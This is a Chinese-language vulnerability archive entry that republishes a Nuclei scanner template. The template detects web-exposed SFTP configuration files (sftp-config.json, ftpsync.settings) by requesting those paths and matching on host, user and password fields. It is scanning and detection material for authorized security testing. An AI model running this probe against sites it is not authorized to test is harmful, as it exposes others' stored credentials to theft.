---
title: 'sftp-credentials-exposure: SFTP Configuration File - Credentials Exposure'
cve: ''
severity: 高危
type: ''
vendor: southrivertech
product: SFTP Configuration File
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/sftp-credentials-exposure.yaml
biupoc_url: https://poc.biu.life/ti/Jl3kTOtncMgutZLXLoTCOmmyc_Q2U4RCmPftzE7r86bcJMa3LwoRBhaV7VYBAzzroUbFBVXcltPxuyGCUDh5R36_gDMb84HoyN86eEC77z_M0buw
references:
- https://beaglesecurity.com/blog/vulnerability/sftp-credentials-exposure.html
- https://blog.sucuri.net/2012/11/psa-sftpftp-password-exposure-via-sftp-config-json.html
- https://www.acunetix.com/vulnerabilities/web/possible-sublime-sftp-config-file-detected/
- https://cxsecurity.com/issue/WLB-2023090071
---

# sftp-credentials-exposure: SFTP Configuration File - Credentials Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Jl3kTOtncMgutZLXLoTCOmmyc_Q2U4RCmPftzE7r86bcJMa3LwoRBhaV7VYBAzzroUbFBVXcltPxuyGCUDh5R36_gDMb84HoyN86eEC77z_M0buw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SFTP Configuration File
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SFTP configuration file was detected.

## PoC

```yaml
id: sftp-credentials-exposure

info:
  name: SFTP Configuration File - Credentials Exposure
  author: geeknik,sheikhrishad
  severity: high
  description: SFTP configuration file was detected.
  reference:
    - https://blog.sucuri.net/2012/11/psa-sftpftp-password-exposure-via-sftp-config-json.html
    - https://www.acunetix.com/vulnerabilities/web/sftp-ftp-credentials-exposure/
    - https://codexns.io/products/sftp_for_sublime/settings
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-200
    cpe: cpe:2.3:a:southrivertech:titan_sftp_server:*:*:*:*:windows:*:*:*
  metadata:
    verified: true
    max-request: 2
    github-query: filename:sftp-config.json
    product: titan_sftp_server
    vendor: southrivertech
  tags: sftp,config,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/sftp-config.json"
      - "{{BaseURL}}/ftpsync.settings"

    matchers:
      - type: word
        part: body
        words:
          - '"host":'
          - '"user":'
          - '"password":'
          - '"remote_path":'
        condition: and

      - type: word
        part: body
        words:
          - "file_permissions"
          - "extra_list_connections"
        condition: and
# digest: 490a004630440220665e1173f4fe48fa39a96037b109d6b308bf076c3e6ca604d82991c204c98d9c02207b21c0c86d4d4b25b55e94270f855bdddfc3665dab443984fd0d43da303efd32:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sftp-credentials-exposure-sftp-configuration-file-credentials-exposure.yaml`](../../pocs/2025/2025_sftp-credentials-exposure-sftp-configuration-file-credentials-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/sftp-credentials-exposure.yaml
- https://beaglesecurity.com/blog/vulnerability/sftp-credentials-exposure.html
- https://blog.sucuri.net/2012/11/psa-sftpftp-password-exposure-via-sftp-config-json.html
- https://www.acunetix.com/vulnerabilities/web/possible-sublime-sftp-config-file-detected/
- https://cxsecurity.com/issue/WLB-2023090071
